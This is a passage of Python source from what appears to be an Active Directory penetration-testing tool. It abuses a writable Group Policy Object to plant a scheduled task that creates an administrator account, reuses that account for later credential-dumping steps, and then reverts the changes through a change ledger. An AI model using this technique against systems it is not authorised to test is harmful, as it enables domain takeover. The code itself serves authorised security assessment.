    ``reverted_confirmed`` (it was created); an account that was never there
    discards the write-ahead entry; anything else is ``manual_required`` so a
    possible leftover is disclosed. Never raises.
    """
    from adscan_internal.services import cleanup_taxonomy as _tax  # noqa: PLC0415
    from adscan_internal.services.cleanup_verification import (  # noqa: PLC0415
        VERIFY_ACCOUNT_DELETED,
    )
    from adscan_internal.services.exploitation.gpo_applies_to import (  # noqa: PLC0415
        created_account_removal,
    )
    from adscan_internal.services.native_account_cleanup import (  # noqa: PLC0415
        EVIDENCE_ACCOUNT_EXISTED,
        delete_minted_account_as,
    )
    from adscan_internal.services.revert_credentials import (  # noqa: PLC0415
        KIND_CCACHE,
        KIND_NT_HASH,
        KIND_PASSWORD,
        run_revert_with_precedence,
    )

    scope, host = _created_account_target(ctx)
    host_label = ctx.filter_dns or ctx.target_ip or ctx.filter_netbios
    instructions, object_label = created_account_removal(
        created_user, host=host_label, target_is_dc=ctx.target_is_dc
    )
    ledger = ctx.ledger

    # Whether a pre-delete read FOUND the account. An account that was never
    # observed signing in may still have been created (the policy applied and the
    # wait did not see it): removing it is then a real revert of a real change,
    # never "the change was never applied".
    evidence: dict[str, Any] = {}

    def _delete_and_confirm(candidate: Any) -> tuple[bool, str | None]:
        return delete_minted_account_as(
            getattr(shell, "domains_data", None) or {},
            candidate,
            domain=ctx.target_domain,
            host=host,
            username=created_user,
            scope=scope,
            evidence=evidence,
        )

    confirmed = False
    try:
        result = run_revert_with_precedence(
            shell,
            ledger=(ledger if observed and change_id else None),
            change_id=(change_id if observed and change_id else None),
            domain=ctx.target_domain,
            purpose=_CREATED_ACCOUNT_CHANGE_KIND,
            revert_and_confirm=_delete_and_confirm,
            verification_method=VERIFY_ACCOUNT_DELETED,
            manual_instructions=instructions,
            object_dn=object_label,
            # A member's created account is LOCAL to the host, so it is not a
            # domain credential the precedence could use; on a DC it is a domain
            # account and is offered last. The acting principal is never passed.
            creator_username=(created_user if ctx.target_is_dc else ""),
            creator_secret=(created_pwd if ctx.target_is_dc else ""),
            creator_domain=ctx.target_domain,
            supported_kinds=(KIND_PASSWORD, KIND_NT_HASH, KIND_CCACHE),
            description="GPOImmediateTask created administrator deletion",
        )
        confirmed = bool(getattr(result, "confirmed", False))
    except Exception as exc:  # noqa: BLE001
        print_exception(exception=exc)
        confirmed = False

    existed = bool(evidence.get(EVIDENCE_ACCOUNT_EXISTED))
    if found_at_cleanup is not None and existed and not observed:
        found_at_cleanup["found"] = True
    if not observed and change_id and ledger is not None:
        try:
            if confirmed and existed:
                # The account was there and is gone: a created account, reverted
                # and re-read. The record says so (the client's own logs show the
                # creation and the deletion), never "never applied".
                ledger.update_detail(change_id, account_found_at_cleanup=True)
                ledger.mark_reverted_confirmed(
                    change_id, verification_method=VERIFY_ACCOUNT_DELETED
                )
            elif confirmed:
                ledger.discard_change(change_id)
            else:
                ledger.mark_manual_required(
                    change_id,
                    reason=_tax.MANUAL_REASON_REVERT_FAILED,
                    remediation_command=instructions,
                    remediation_object_dn=object_label,
                    error=(
                        "the account the Group Policy task may have created could not "
                        "be confirmed removed by an account that administers the target"
                    ),
                )
        except Exception as exc:  # noqa: BLE001
            print_exception(exception=exc)
    return confirmed


async def _revert_gpo_applies_to(
    shell: Any,
    *,
    ctx: "_GpoStepPlantContext",
    created_user: str,
    created_pwd: str,
    plant_state: dict[str, Any],
) -> bool:
    """Undo the GPO plant FIRST, then delete the created administrator.

    Order matters: removing the scheduled-task item from the GPO first means the
    target cannot re-create the account at its next refresh after we delete it.
    The GPO item is reverted through the plant's own undo (the shared precedence,
    which includes the author's GPO write right); the account through
    :func:`_revert_created_account` (an account that administers the target).
    Returns True only when both confirmed. Never raises.
    """
    gpo_ok = await _undo_gpo_plant(plant_state)
    account_ok = _delete_created_account_and_retire_credential(
        shell,
        ctx,
        created_user=created_user,
        created_pwd=created_pwd,
        plant_state=plant_state,
    )
    return gpo_ok and account_ok


async def _undo_gpo_plant(plant_state: dict[str, Any]) -> bool:
    """Undo the scheduled-task item on the GPO (the plant's own undo). Never raises."""
    undo = plant_state.get("undo")
    if not callable(undo):
        return True
    try:
        return bool(await undo())
    except Exception as exc:  # noqa: BLE001
        print_exception(exception=exc)
        return False


def _delete_created_account_and_retire_credential(
    shell: Any,
    ctx: "_GpoStepPlantContext",
    *,
    created_user: str,
    created_pwd: str,
    plant_state: dict[str, Any],
) -> bool:
    """Delete the created administrator, then retire its stored credential.

    The deletion runs through the shared revert precedence
    (:func:`_revert_created_account`); the credential is retired in the same
    step, whatever the deletion outcome: once ADscan is done with the account no
    later step may authenticate as it (if the deletion could not be confirmed,
    the ledger entry carries the native removal for the client). Never raises.
    """
    confirmed = _revert_created_account(
        shell,
        ctx,
        created_user=created_user,
        created_pwd=created_pwd,
        change_id=str(plant_state.get("account_change_id") or ""),
        observed=bool(plant_state.get("observed")),
        # ``found`` is set when an account the wait never saw turned out to
        # exist at the delete: the step then says the policy did apply.
        found_at_cleanup=plant_state,
    )
    if plant_state.get("observed"):
        _retire_created_account_credential(shell, ctx, created_user, created_pwd)
        _retire_created_account_graph_edges(shell, ctx, created_user)
    return confirmed


def _record_created_dc_administrator(
    shell: Any, ctx: "_GpoStepPlantContext", created_user: str
) -> bool:
    """Record the created account's membership of the domain's Administrators.

    The group is resolved by SID (``S-1-5-32-544``); its name is whatever the
    directory calls it. Never raises.
    """
    try:
        from adscan_internal.services.builtin_principal_identity import (  # noqa: PLC0415
            BUILTIN_ADMINISTRATORS_SID,
            resolve_builtin_alias,
        )
        from adscan_internal.services.membership_snapshot import (  # noqa: PLC0415
            add_runtime_user_group_membership,
        )

        group = resolve_builtin_alias(shell, ctx.target_domain, BUILTIN_ADMINISTRATORS_SID)
        return bool(
            add_runtime_user_group_membership(
                shell,
                ctx.target_domain,
                username=created_user,
                group_name=group.name,
                source="gpoimmediatetask",
                evidence={
                    "group_sid": BUILTIN_ADMINISTRATORS_SID,
                    "target_host": ctx.filter_dns or ctx.filter_netbios,
                    "gpo": getattr(ctx.chosen, "gpo_object_id", ""),
                },
                origin_kind="adscan_provisioned",
                origin_technique="gpo_immediate_task",
                origin_relation="GPOImmediateTask",
                cleanup_behavior="route_end",
            )
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return False


def _retire_created_account_graph_edges(
    shell: Any, ctx: "_GpoStepPlantContext", created_user: str
) -> int:
    """Retire what the graph recorded for the created account, with the account.

    Its Administrators membership on a domain controller, its local-admin edge
    on a member: a deleted ADscan account must never come back as a route
    source. Never raises.
    """
    try:
        from adscan_internal.services.membership_snapshot import (  # noqa: PLC0415
            retire_runtime_principal_edges,
        )

        return retire_runtime_principal_edges(
            shell,
            ctx.target_domain,
            username=created_user,
            origin="gpoimmediatetask_route_end",
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return 0


def _retire_created_account_credential(
    shell: Any, ctx: "_GpoStepPlantContext", username: str, password: str
) -> bool:
    """Remove the created administrator's credential from the store it went to.

    A DC's created account is a domain credential: the entry and its
    sidecars (Kerberos keys, metadata) go together, since a record left behind
    would advertise an account that no longer exists. The removal is scoped to
    the secret ADscan generated and checked against the entry's
    ``adscan_provisioned`` origin, so a client credential is never removed. A member's is a local
    credential under ``local_credentials[host][smb]``. Never raises.
    """
    try:
        from adscan_internal.services.credential_store_service import (  # noqa: PLC0415
            CredentialStoreService,
        )

        domains_data = getattr(shell, "domains_data", None) or {}
        store = CredentialStoreService()
        if ctx.target_is_dc:
            removed = store.retire_adscan_provisioned_credential(
                domains_data=domains_data,
                domain=ctx.target_domain,
                username=username,
                secret=password,
            )
        else:
            removed = store.remove_local_credential(
                domains_data=domains_data,
                domain=ctx.target_domain,
                host=_created_account_store_host(ctx),
                service=_CREATED_LOCAL_ADMIN_SERVICE,
                username=username,
            )
        if removed and getattr(shell, "current_workspace_dir", None) and hasattr(
            shell, "save_workspace_data"
        ):
            shell.save_workspace_data()
        return bool(removed)
    except Exception as exc:  # noqa: BLE001
        print_exception(exception=exc)
        return False


def _schedule_created_account_route_end_revert(
    shell: Any,
    ctx: "_GpoStepPlantContext",
    *,
    created_user: str,
    created_pwd: str,
    plant_state: dict[str, Any],
) -> None:
    """Owe the created administrator's deletion at the end of the current route.

    The GPO item is already undone; the account stays for the route's next steps
    (founder decision 2026-11-24) and is deleted, with its credential retired,
    when the route ends however it ends. Its ledger entry was written ahead and
    scheduled for revert, so a run that dies first leaves it to the next
    session's interrupted-change recovery.
    """
    from adscan_internal.services.route_artifact_registry import (  # noqa: PLC0415
        MATERIAL_DOMAIN_CREDENTIAL,
        MATERIAL_LOCAL_CREDENTIAL,
        record_route_material,
        register_route_deferred_revert,
    )

    def _revert_at_route_end() -> bool:
        return _delete_created_account_and_retire_credential(
            shell,
            ctx,
            created_user=created_user,
            created_pwd=created_pwd,
            plant_state=plant_state,
        )

    register_route_deferred_revert(
        shell,
        key=f"gpoimmediatetask_created_account:{ctx.target_domain}:{created_user}",
        description="GPOImmediateTask created administrator deletion",
        revert=_revert_at_route_end,
    )
    # Record the created administrator as THIS route's own material, so the actor
    # resolver's first rung authenticates a later step (DumpLSA / DCSync) as it and
    # never borrows another route's ticket or machine account. The GPO group add
    # applies on the target's own gpupdate cycle, so a step that runs before it lands
    # fails honestly as this account rather than proving the route with foreign
    # material.
    try:
        record_route_material(
            shell,
            kind=(
                MATERIAL_DOMAIN_CREDENTIAL
                if ctx.target_is_dc
                else MATERIAL_LOCAL_CREDENTIAL
            ),
            principal=created_user,
            # The key the credential is stored under (the DNS name, else the
            # address), so this record and the one the credential seam wrote
            # are ONE material: with the address here a step that names the
            # host by name never matched the "created" record.
            host="" if ctx.target_is_dc else _created_account_store_host(ctx),
            scope="domain" if ctx.target_is_dc else "local",
            created=True,
        )
    except Exception as exc:  # noqa: BLE001 - bookkeeping never blocks a run
        telemetry.capture_exception(exc)
        print_exception(exception=exc)


async def _gpo_read_back_item_present(
    ctx: "_GpoStepPlantContext", created_user: str
) -> bool | None:
    """Read the planted ScheduledTasks.xml back from SYSVOL (read-only).

    Returns ``True`` when our item is present, ``False`` when the file was read
    and our item is absent, and ``None`` when the store could not be read (so a
    caller treats "unreadable" as inconclusive, never as a block). Any
    authenticated user can read SYSVOL; this uses the executing principal.
    """
    gpc_path = str(getattr(ctx.chosen, "gpc_path", "") or "").rstrip("\\")
    if not gpc_path:
        return None
    sched_xml = f"{gpc_path}\\Machine\\Preferences\\ScheduledTasks\\ScheduledTasks.xml"
    try:
        from adscan_internal.services.smb_transport import (  # noqa: PLC0415
            SMBConfig,
            read_unc_file_bytes,
            smb_machine_with_fallback,
        )

        smb_config = SMBConfig(
            target_ip=ctx.dc_ip,
            domain=ctx.target_domain,
            username=ctx.exec_username,
            password=ctx.exec_password,
            target_hostname=ctx.dc_fqdn,
        )
        async with smb_machine_with_fallback(smb_config) as machine:
            data = await read_unc_file_bytes(machine, sched_xml, max_bytes=1 * 1024 * 1024)
    except Exception as exc:  # noqa: BLE001 - unreadable store is inconclusive
        print_exception(exception=exc)
        return None
    if not data:
        return False
    text = data.decode("utf-16-le", errors="ignore") + data.decode("utf-8", errors="ignore")
    return "ADscanPathTask" in text or str(created_user) in text


async def _gpo_read_gpo_version(
    ctx: "_GpoStepPlantContext", dc_ip: str, dc_fqdn: str
) -> tuple[int | None, str | None]:
    """Read the GPO's ``versionNumber`` + ``gPCMachineExtensionNames`` from one DC.

    Returns ``(version, machine_extension_names)``; version is ``None`` when the
    read failed (inconclusive, never a definite 0). Reuses the LDAP transport the
    plant uses (LDAPS with automatic fallback).
    """
    try:
        from adscan_internal.services.ldap_transport_service import (  # noqa: PLC0415
            ADscanLDAPConfig,
            async_connect_with_ldap_fallback,
        )

        config = ADscanLDAPConfig(
            domain=ctx.target_domain,
            dc_ip=dc_ip,
            use_ldaps=True,
            use_kerberos=True,
            username=ctx.exec_username,
            password=ctx.exec_password,
            kerberos_target_hostname=dc_fqdn,
            auth_domain=ctx.auth_domain or ctx.target_domain,
        )
        client, _used = await async_connect_with_ldap_fallback(config)
        try:
            async for entry, err in client.pagedsearch(
                "(objectClass=*)",
                ["versionNumber", "gPCMachineExtensionNames"],
                tree=ctx.chosen.gpo_dn,
                search_scope=0,
            ):
                if err is not None or not isinstance(entry, dict):
                    continue
                attrs = entry.get("attributes", {}) or {}
                raw_v = attrs.get("versionNumber")
                if isinstance(raw_v, list):
                    raw_v = raw_v[0] if raw_v else None
                raw_ext = attrs.get("gPCMachineExtensionNames")
                if isinstance(raw_ext, list):
                    raw_ext = raw_ext[0] if raw_ext else None
                try:
                    version = int(raw_v) if raw_v is not None else None
                except (TypeError, ValueError):
                    version = None
                return version, (str(raw_ext) if raw_ext is not None else None)
        finally:
            try:
                await client.disconnect()
            except Exception:  # noqa: BLE001
                pass
    except Exception as exc:  # noqa: BLE001
        print_exception(exception=exc)
    return None, None


async def _gpo_read_gpt_ini_version(ctx: "_GpoStepPlantContext", dc_ip: str, dc_fqdn: str) -> int | None:
    """Read the ``Version=`` integer from the GPO's ``gpt.ini`` on one DC (SMB).

    ``None`` when the file could not be read (inconclusive).
    """
    gpc_path = str(getattr(ctx.chosen, "gpc_path", "") or "").rstrip("\\")
    if not gpc_path:
        return None
    # Rewrite the UNC host (a DFS domain name) to the specific DC, so the read
    # targets the DC we wrote to, not whichever the namespace resolves.
    parts = gpc_path.replace("/", "\\").strip("\\").split("\\")
    if len(parts) < 2:
        return None
    gpt_unc = "\\\\" + dc_fqdn + "\\" + "\\".join(parts[1:]) + "\\gpt.ini"
    try:
        from adscan_internal.services.smb_transport import (  # noqa: PLC0415
            SMBConfig,
            read_unc_file_bytes,
            smb_machine_with_fallback,
        )

        smb_config = SMBConfig(
            target_ip=dc_ip,
            domain=ctx.target_domain,
            username=ctx.exec_username,
            password=ctx.exec_password,
            target_hostname=dc_fqdn,
        )
        async with smb_machine_with_fallback(smb_config) as machine:
            data = await read_unc_file_bytes(machine, gpt_unc, max_bytes=64 * 1024)
    except Exception as exc:  # noqa: BLE001
        print_exception(exception=exc)
        return None
    text = bytes(data or b"").decode("utf-8", errors="ignore")
    import re  # noqa: PLC0415

    match = re.search(r"(?im)^\s*Version\s*=\s*(\d+)", text)
    return int(match.group(1)) if match else None


async def _gpo_publication_verdict(ctx: "_GpoStepPlantContext", created_user: str):
    """Read the plant back from the policy store (read-only): item, version, replication."""
    from adscan_internal.services.exploitation.gpo_applies_to import (  # noqa: PLC0415
        PublicationVerdict,
    )
    from adscan_internal.services.gpo_refresh_window import (  # noqa: PLC0415
        evaluate_version_consistency,
    )

    item_read = await _gpo_read_back_item_present(ctx, created_user)
    ad_version, machine_ext = await _gpo_read_gpo_version(ctx, ctx.dc_ip, ctx.dc_fqdn)
    gpt_version = await _gpo_read_gpt_ini_version(ctx, ctx.dc_ip, ctx.dc_fqdn)
    version_consistent = evaluate_version_consistency(ad_version, gpt_version, machine_ext)

    # Replication to the DC the target reads policy from: only checked for a DC
    # target that is a DISTINCT, reachable DC (a member's logon DC is not cheaply
    # knowable, so it stays "not checked" / None). SYSVOL on the write DC is the
    # authoritative read otherwise.
    replicated: bool | None = None
    target_dc_fqdn = ""
    if (
        ctx.target_is_dc
        and ctx.target_ip
        and str(ctx.target_ip) != str(ctx.dc_ip)
    ):
        target_dc_fqdn = ctx.filter_dns or ctx.target_ip
        tgt_version, _ext = await _gpo_read_gpo_version(ctx, ctx.target_ip, ctx.filter_dns)
        if tgt_version is not None and ad_version is not None:
            replicated = bool(tgt_version >= ad_version and ad_version > 0)
        # tgt unreadable -> None ("replication to the target's DC not checked")

    return PublicationVerdict(
        item_present=(item_read is not False),
        version_consistent=version_consistent,
        replicated_to_target_dc=replicated,
        writing_dc=ctx.dc_fqdn,
        target_dc=target_dc_fqdn,
    )


def _force_actor_is_admin(ctx: "_GpoStepPlantContext", rc: Any) -> bool:
    """Live check that ``rc`` is administrator on the target (one authenticated probe).

    Goes through the native stack (and so the auth-attempt guard). A member is
    checked on itself; a DC is checked on any reachable DC (its "local" admin is
    BUILTIN\\Administrators, a domain group). Best-effort: any failure is "not
    this actor", never fatal.
    """
    try:
        from adscan_core.async_bridge import run_on_new_loop  # noqa: PLC0415
        from adscan_internal.services.smb_privilege import (  # noqa: PLC0415
            verify_domain_user_local_admin,
        )

        host = ctx.dc_ip if ctx.target_is_dc else ctx.target_ip
        fqdn = ctx.dc_fqdn if ctx.target_is_dc else ctx.filter_dns
        result = run_on_new_loop(
            verify_domain_user_local_admin(
                domain=str(getattr(rc, "domain", "") or ctx.target_domain),
                username=rc.username,
                credential=rc.secret,
                host=host,
                target_hostname=fqdn,
            )
        )
        return bool(getattr(result, "is_admin", False)) or bool(getattr(result, "success", False))
    except Exception as exc:  # noqa: BLE001
        print_exception(exception=exc)
        return False


def _resolve_force_refresh_actor(shell: Any, ctx: "_GpoStepPlantContext"):
    """Pick the account to force the refresh with, in the shared revert order.

    The order is the revert-credential ladder's own (``revert_candidates``: the
    client's cleanup account, then a verified privileged credential, then the
    acting account). Forcing is not the step's proof (an attacker simply waits
    the window; the proof is the created account signing in), so the account
    that forces it is never the route's actor and carries no route lineage; the
    report states which kind of account triggered the refresh.

    Reuses that ladder as the source of candidates (never re-deriving the actor
    logic), live-probes each as
    administrator on the target through :func:`_force_actor_is_admin`, and returns
    ``(ForceActorCandidate, RevertCandidate)`` for the first that is admin, else
    ``(None, None)``. The pure ladder walk is :func:`select_force_refresh_actor`.
    """
    from adscan_internal.services.exploitation.gpo_force_refresh import (  # noqa: PLC0415
        FORCE_REFRESH_CHANGE_KIND,
    )
    from adscan_internal.services.gpo_refresh_window import (  # noqa: PLC0415
        ForceActorCandidate,
        select_force_refresh_actor,
    )
    from adscan_internal.services.revert_credentials import (  # noqa: PLC0415
        ROLE_CLEANUP,
        ROLE_CLEANUP_SAVED,
        revert_candidates,
    )

    try:
        candidates = revert_candidates(
            shell,
            domain=ctx.target_domain,
            purpose=FORCE_REFRESH_CHANGE_KIND,
            creator_username=ctx.exec_username,
            creator_secret=ctx.exec_password,
            creator_domain=ctx.auth_domain,
        )
    except Exception as exc:  # noqa: BLE001
        print_exception(exception=exc)
        return None, None

    by_user: dict[str, Any] = {}
    force_cands: list[Any] = []
    cleanup_roles = {ROLE_CLEANUP, ROLE_CLEANUP_SAVED}
    for rc in candidates:
        if not getattr(rc, "usable", False) or rc.username in by_user:
            continue
        by_user[rc.username] = rc
        force_cands.append(
            ForceActorCandidate(
                kind=rc.role,
                username=rc.username,
                controlled_by_assessment=rc.role not in cleanup_roles,
            )
        )

    chosen = select_force_refresh_actor(
        force_cands, lambda fc: _force_actor_is_admin(ctx, by_user[fc.username])
    )
    if chosen is None:
        return None, None
    return chosen, by_user.get(chosen.username)


async def _force_task_remove_and_confirm(
    host_ip: str, host_fqdn: str, task_name: str, candidate: Any
) -> tuple[bool, str | None]:
    """Delete the force-refresh task as ``candidate`` and re-read the task list.

    The transport of the shared revert precedence for this change: ``(True,
    None)`` only when the re-read no longer lists the task (an already absent
    task also confirms); ``(False, reason)`` otherwise.
    """
    from adscan_internal.services.remote_scheduled_task import (  # noqa: PLC0415
        delete_task_and_confirm,
        scheduler_for_config,
    )

    smb_config = candidate.smb_config(target_ip=host_ip, target_hostname=host_fqdn or host_ip)
    async with scheduler_for_config(smb_config) as rpc:
        return await delete_task_and_confirm(rpc, task_name)


async def _trigger_force_refresh(shell: Any, ctx: "_GpoStepPlantContext", rc: Any):
    """Register, run and remove a ``gpupdate /force`` task on the target. Live I/O.

    Runs the pure cleanup-contract sequencer with the real Task Scheduler RPC:
    write-ahead ledger entry, register the task as the resolved administrator,
    schedule its revert (so a crash leaves an actionable entry), wait for it,
    then remove it through the shared revert precedence
    (``run_revert_with_precedence``: the cleanup account, a privileged
    credential, then the account that created it), which deletes, re-reads the
    task list, records who removed it and settles the ledger.
    """
    from adscan_core.async_bridge import run_async_sync  # noqa: PLC0415
    from adscan_internal.services.exploitation.gpo_force_refresh import (  # noqa: PLC0415
        FORCE_REFRESH_CHANGE_KIND,
        WAIT_ATTEMPTS,
        WAIT_INTERVAL_SECONDS,
        force_refresh_outcome,
        gpupdate_task_definition,
    )
    from adscan_internal.services.remote_scheduled_task import (  # noqa: PLC0415
        UNTIL_FINISHED,
        RemoteTaskClient,
        TaskLedger,
        run_short_lived_task,
        scheduler_for_config,
    )
    from adscan_internal.services.revert_credentials import (  # noqa: PLC0415
        KIND_CCACHE,
        KIND_NT_HASH,
        KIND_PASSWORD,
        run_revert_with_precedence,
    )

    definition = gpupdate_task_definition()
    host = (ctx.filter_dns or ctx.target_ip) if not ctx.target_is_dc else (ctx.dc_fqdn or ctx.dc_ip)
    host_ip = ctx.target_ip if not ctx.target_is_dc else ctx.dc_ip
    host_fqdn = ctx.filter_dns if not ctx.target_is_dc else ctx.dc_fqdn
    task_name = definition.name
    ledger = ctx.ledger
    target_label = f"\\\\{host}\\{task_name}"
    removal_command = f"schtasks /delete /tn \\{task_name} /s {host} /f"
    ledger_domain = str(getattr(rc, "domain", "") or ctx.target_domain)
    smb_config = rc.smb_config(target_ip=host_ip, target_hostname=host_fqdn or host_ip)

    # One connection per operation, as the account that forces the refresh.
    # Registration, the wait until the task has STARTED and FINISHED (so no
    # confirmation check is sent while gpupdate still runs) and the task-list
    # read are the shared helper's.
    client = RemoteTaskClient(lambda: scheduler_for_config(smb_config))

    async def _remove(cid: str) -> bool:
        def _revert_and_confirm(candidate: Any) -> tuple[bool, str | None]:
            return run_async_sync(
                _force_task_remove_and_confirm(host_ip, host_fqdn, task_name, candidate)
            )

        result = run_revert_with_precedence(
            shell,
            ledger=ledger,
            change_id=cid,
            domain=ledger_domain,
            purpose=FORCE_REFRESH_CHANGE_KIND,
            revert_and_confirm=_revert_and_confirm,
            verification_method="scheduled_task_list_reread",
            manual_instructions=removal_command,
            object_dn=target_label,
            creator_username=rc.username,
            creator_secret=rc.secret,
            creator_domain=ledger_domain,
            supported_kinds=(KIND_PASSWORD, KIND_NT_HASH, KIND_CCACHE),
            description="GPOImmediateTask forced-refresh task removal",
        )
        return bool(getattr(result, "confirmed", False))

    def _ledger_register() -> str:
        return ledger.register_change(
            kind=FORCE_REFRESH_CHANGE_KIND,
            domain=ledger_domain,
            target=target_label,
            detail={"host": host, "task_name": task_name, "run_as": rc.username},
            method="gpo_force_refresh",
        )

    def _register_undo(cid: str) -> None:
        ledger.mark_revert_scheduled(
            cid,
            remediation_command=removal_command,
            remediation_object_dn=target_label,
            reverted_by="the cleanup account",
        )

    outcome = await run_short_lived_task(
        client,
        definition,
        host=host,
        wait_attempts=WAIT_ATTEMPTS,
        wait_interval=WAIT_INTERVAL_SECONDS,
        until=UNTIL_FINISHED,
        ledger=TaskLedger(
            register=_ledger_register,
            schedule_undo=_register_undo,
            discard=ledger.discard_change,
            remove=_remove,
        ),
    )
    return force_refresh_outcome(outcome)


async def _gpo_created_domain_account_exists(
    ctx: "_GpoStepPlantContext", created_user: str
) -> bool | None:
    """Whether the account the policy creates on a DC exists in the directory.

    A read of the name with the acting account's directory access: no secret of
    the created account is sent, so the wait can ask it before the account
    exists without a single refused sign-in. ``True`` found, ``False`` a
    completed read that did not find it, ``None`` when the read failed
    (inconclusive, never a definite absence). Domain controllers only: a
    member's created account is local to that host and not in the directory.
    """
    try:
        from adscan_internal.services.ldap_transport_service import (  # noqa: PLC0415
            ADscanLDAPConfig,
            async_connect_with_ldap_fallback,
        )

        config = ADscanLDAPConfig(
            domain=ctx.target_domain,
            dc_ip=ctx.dc_ip,
            use_ldaps=True,
            use_kerberos=True,
            username=ctx.exec_username,
            password=ctx.exec_password,
            kerberos_target_hostname=ctx.dc_fqdn,
            auth_domain=ctx.auth_domain or ctx.target_domain,
        )
        client, _used = await async_connect_with_ldap_fallback(config)
        try:
            user, err = await client.get_user(created_user)
            if err is not None:
                return None
            return user is not None
        finally:
            try:
                await client.disconnect()
            except Exception:  # noqa: BLE001
                pass
    except Exception as exc:  # noqa: BLE001
        print_exception(exception=exc)
        return None


def _created_account_confirm_kwargs(
    ctx: "_GpoStepPlantContext", created_user: str, created_pwd: str
) -> dict[str, Any]:
    """How the created account is signed in as, by where the policy created it.

    On a DC it is a DOMAIN account, looked up in the directory before any
    sign-in. On a member it is LOCAL to that host: the sign-in is pinned to the
    host's own account domain (a domain sign-in is forwarded to a domain
    controller, which has no such account, and can never succeed).
    """
    if ctx.target_is_dc:

        async def _exists() -> bool | None:
            return await _gpo_created_domain_account_exists(ctx, created_user)

        return {
            "domain_of_host": ctx.target_domain,
            "username": created_user,
            "password": created_pwd,
            "target_host": ctx.dc_ip,
            "target_hostname": ctx.dc_fqdn,
            "local_account": False,
            "account_exists": _exists,
        }
    return {
        "domain_of_host": ctx.target_domain,
        "username": created_user,
        "password": created_pwd,
        "target_host": ctx.target_ip,
        "target_hostname": ctx.filter_dns,
        "local_account": True,
        "local_account_domain": (ctx.filter_netbios or None),
    }


async def _gpo_account_present_now(
    ctx: "_GpoStepPlantContext", created_user: str, created_pwd: str
) -> bool | None:
    """Whether the created account authenticates right now (read-only presence).

    ``True`` on a positive authentication (the account exists and is an
    administrator where the policy targeted), else ``None`` (inconclusive: a
    failed auth may be "not applied yet" OR unreachable, which this never reads
    as a definite absence). Used at revert time to catch a late application the
    in-wait poll missed.
    """
    try:
        from adscan_internal.services.exploitation.gpo_applies_to import (  # noqa: PLC0415
            confirm_local_admin_appeared,
        )

        outcome = await confirm_local_admin_appeared(
            **_created_account_confirm_kwargs(ctx, created_user, created_pwd),
            deadline_seconds=0.0,  # one probe, no waiting: a point-in-time check
        )
    except Exception as exc:  # noqa: BLE001
        print_exception(exception=exc)
        return None
    return True if outcome.observed else None


def run_exploit_gpo_immediate_task_for_step(
    shell: Any,
    context: Any,
    *,
    target_dn: str | None = None,
    target_object_id: str | None = None,
) -> bool:
    """Plant a GPO Immediate Scheduled Task for a single attack-path ACE step.

    Non-interactive, single-target counterpart to :func:`run_exploit_gpo_abuse`.
    The GPO is fixed by the attack path (via ``context``), so there is no
    operator selection: ADscan resolves that one GPO into a
    :class:`WritableGPOCandidate` — reusing the ``gpc_path`` resolution in
    :func:`discover_writable_gpos` — plants the Immediate Scheduled Task with
    the shipped exploitation service, and reverts it inline (``auto_rollback``)
    so an autonomous audit run never leaves an unreverted change on the client
    estate. Every mutation and its undo are recorded in the session
    :class:`EnvironmentChangeLedger`, exactly like the operator wizard.

    The plant proves WRITE access to the GPO, not code execution: the benign
    marker payload never runs, because the change is rolled back before the
    next ``gpupdate`` cycle applies it. So a completed plant records an
    unproven outcome (``record_ace_step_unproven_outcome``, reason code
    ``write_proven_execution_not_observed``) and returns False; the executor
    settles the step at ``attempted`` with that cause, never ``success``.

    Returns False in every case: a failed plant records no unproven outcome and
    halts the path as a failure; a completed plant halts it as attempted.
    """
    try:
        target_domain = (
            getattr(context, "target_domain", "")
            or getattr(context, "domain", "")
            or ""
        ).strip()
        exec_username = (getattr(context, "exec_username", "") or "").strip()
        exec_password = getattr(context, "exec_password", "") or ""
        auth_domain = (getattr(context, "domain", "") or target_domain).strip()
        if not (target_domain and exec_username and exec_password):
            print_error(
                "GPO step: incomplete execution context (domain / user / "
                "credential missing)."
            )
            return False

        workspace_dir = _resolve_workspace_dir(shell)
        if workspace_dir is None:
            print_error(
                "GPO step: no active workspace to read writable-GPO findings "
                "from. Run the LDAP collector against this domain first."
            )
            return False

        ledger = ledger_or_warn(shell)
        if ledger is None:
            print_error(
                "GPO step: no environment_change_ledger on the session; "
                "refusing to plant a change that cannot be recorded for rollback."
            )
            return False

        from adscan_internal.models.domain import resolve_dc_ip  # noqa: PLC0415

        domains_data = getattr(shell, "domains_data", {}) or {}
        entry = (
            domains_data.get(target_domain)
            if isinstance(domains_data, dict)
            else None
        )
        dc_ip = (resolve_dc_ip(entry) if isinstance(entry, dict) else None) or ""
        if not dc_ip:
            print_error(
                "GPO step: could not resolve a DC IP for "
                f"{mark_sensitive(target_domain, 'domain')}."
            )
            return False
        dc_fqdn = _resolve_dc_fqdn(shell, target_domain) or dc_ip

        # Resolve the single path-fixed GPO into a writable candidate. The
        # filter also does the deterministic gpc_path (SYSVOL UNC) resolution,
        # so we never re-implement it here. include_unlinked=True: the attack
        # graph already grounds the edge, so even an unlinked-but-writable GPO
        # is a valid target for the plant.
        try:
            candidates = run_on_new_loop(
                discover_writable_gpos(
                    workspace_dir=workspace_dir,
                    domain=target_domain,
                    principal=exec_username,
                    include_unlinked=True,
                )
            )
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_error(f"GPO step: writable-GPO discovery failed: {exc}")
            return False

        chosen = _match_gpo_candidate(
            candidates,
            target_dn=target_dn,
            target_object_id=target_object_id,
            to_label=getattr(context, "to_label", "") or "",
            target_sam_or_label=getattr(context, "target_sam_or_label", "") or "",
        )
        if chosen is None:
            print_warning(
                "GPO step: the target GPO is not resolvable as writable from "
                f"the current principal {mark_sensitive(exec_username, 'user')} "
                "in the workspace attack graph. Re-run the LDAP collector to "
                "refresh ACL state."
            )
            return False
        if not chosen.gpc_path:
            print_warning(
                "GPO step: resolved the target GPO but could not determine its "
                "SYSVOL path (gPCFileSysPath); cannot plant the Immediate Task."
            )
            return False

        # Item-level targeting: a plant is scoped to exactly ONE computer the
        # GPO reaches, so even the benign marker (reverted before any gpupdate)
        # could never run on more than that one host. Without a target the plant
        # is declined (the safety cornerstone).
        target = resolve_single_target_computer(shell, target_domain, chosen.gpo_object_id)
        if target is None:
            print_warning(
                "GPO step: the writable GPO reaches no computer in the attack "
                "graph, so there is no single computer to item-target the task "
                "to; the plant is declined."
            )
            return False
        filter_netbios, filter_dns = target

